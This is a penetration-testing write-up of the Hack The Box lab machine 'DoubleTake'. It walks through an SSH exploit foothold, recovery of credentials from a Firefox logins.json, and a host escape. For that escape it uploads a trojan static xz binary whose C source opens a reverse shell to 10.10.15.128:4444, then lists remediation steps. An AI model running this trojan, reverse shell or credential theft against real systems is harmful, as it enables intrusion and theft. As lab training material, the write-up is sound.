# Assessment Field Notes: DoubleTake (Hack The Box)

![Hack The Box](https://img.shields.io/badge/Platform-Hack%20The%20Box-green?style=for-the-badge&logo=hackthebox)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=for-the-badge)
![OS](https://img.shields.io/badge/OS-Linux-blue?style=for-the-badge)
![Assessor](https://img.shields.io/badge/Assessor-araizcorp%20Security%20Labs-blue?style=for-the-badge)

Independent penetration testing notes for **DoubleTake** (Hack The Box), documented by **AraizCorp Security Labs**.

> **Tooling & Research:** [`SALTPHANTOM-SSH` (`CVE-2026-123158`)](https://github.com/araizcorp/CVE-2026-123158-SALTPHANTOM-SSH)

---

## Engagement Summary

| Item | Observed Detail |
| :--- | :--- |
| **Target** | `10.129.248.123` (`doubletake.htb`) |
| **Exposed Services** | `22/tcp` (OpenSSH 10.6 on Alpine/musl), `80/tcp` (nginx 1.24.0, Basic Auth `Zentara`) |
| **Initial Foothold** | `alpine` container shell via `saltphantom_ssh.py` (`CVE-2026-123158`) |
| **Lateral Pivot** | `bob` via credentials recovered from Firefox profile `zentara.default` |
| **Host Escalation** | Docker archive decompression abuse (`CVE-2026-41567`) via `/deploy` |

---

## 1. Service Discovery

```bash
nmap -sV -sC -p- 10.129.248.123
```

![Service discovery](./images/step-06.png)

Port `80/tcp` enforces HTTP Basic Authentication (`Zentara`), while `22/tcp` exposes OpenSSH 10.6 running inside an Alpine/musl environment.

---

## 2. SSH Validation (`SALTPHANTOM-SSH`)

Using `saltphantom_ssh.py` against `alpine` confirmed the `CVE-2026-123158` authentication edge case on the second attempt of the same transport:

```bash
python saltphantom_ssh.py 10.129.248.123 -p 22 -u alpine -i
```

![SALTPHANTOM-SSH foothold](./images/step-04.png)

---

## 3. Container Enumeration & `bob` Pivot

Inspecting `~/.mozilla/firefox/profiles.ini` revealed the `zentara.default` profile:

```bash
cat ~/.mozilla/firefox/profiles.ini
```

![Firefox profiles.ini](./images/step-01.png)

Listing the profile directory showed `logins.json`:

```bash
ls -la ~/.mozilla/firefox/zentara.default
```

![Firefox profile directory](./images/step-02.png)

Reading `logins.json` exposed Base64-encoded credentials:

```bash
cat /home/alpine/.mozilla/firefox/zentara.default/logins.json
```

![Recovered logins.json](./images/step-03.png)

Decoding the Base64 strings (`bob:CorrectHorseBatteryStaple`) granted SSH access as `bob`:

```bash
echo "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==" | base64 -d
ssh bob@10.129.248.123
```

![SSH access as bob](./images/step-05.png)

Reading the user flag (`<REDACTED_USER_FLAG>`):

```bash
cat user.txt
```

![User flag verification](./images/step-07.png)

---

## 4. Host Escape via `/deploy` (`CVE-2026-41567`)

The `Zentara` `/deploy` endpoint accepts `.tar` and `.tar.xz` archives. First, compile a static trojan `xz` binary:

```bash
cat > xz.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>
int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c",
        "bash -i >& /dev/tcp/10.10.15.128/4444 0>&1", NULL);
    return 1;
}
EOF
gcc -static -o xz xz.c
```

![Static trojan xz compilation](./images/step-09.png)

Package it into `plant.tar` targeting `/usr/bin/xz`:

```bash
mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz
cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..
```

![Packaging plant.tar](./images/step-10.png)

Upload `plant.tar` with `workspace=/` to overwrite `/usr/bin/xz`:

```bash
curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@plant.tar' \
  -F 'workspace=/' \
  http://10.129.248.123/deploy
```

![Uploading plant.tar](./images/step-11.png)

Trigger decompression with a `.tar.xz` archive (`500 Internal Server Error` is expected while the reverse shell blocks):

```bash
echo x > t && tar cf - t | xz > trigger.tar.xz
curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@trigger.tar.xz' \
  -F 'workspace=/workspace' \
  http://10.129.248.123/deploy
```

![Triggering decompression](./images/step-12.png)

Catch the host `root` reverse shell on the listener:

```bash
nc -lvnp 4444
```

![Host root callback](./images/step-13.png)

Verify `/root/root.txt` (`<REDACTED_ROOT_FLAG>`):

```bash
cat /root/root.txt
```

![Root flag verification](./images/step-08.png)

---

## Remediation Checklist

- Patch `musl` / OpenSSH (`CVE-2026-123158`) and enforce key-only SSH (`PasswordAuthentication no`).
- Upgrade Docker Engine past `29.5.0` (`CVE-2026-41567`).
- Purge leftover browser credential stores from container images.
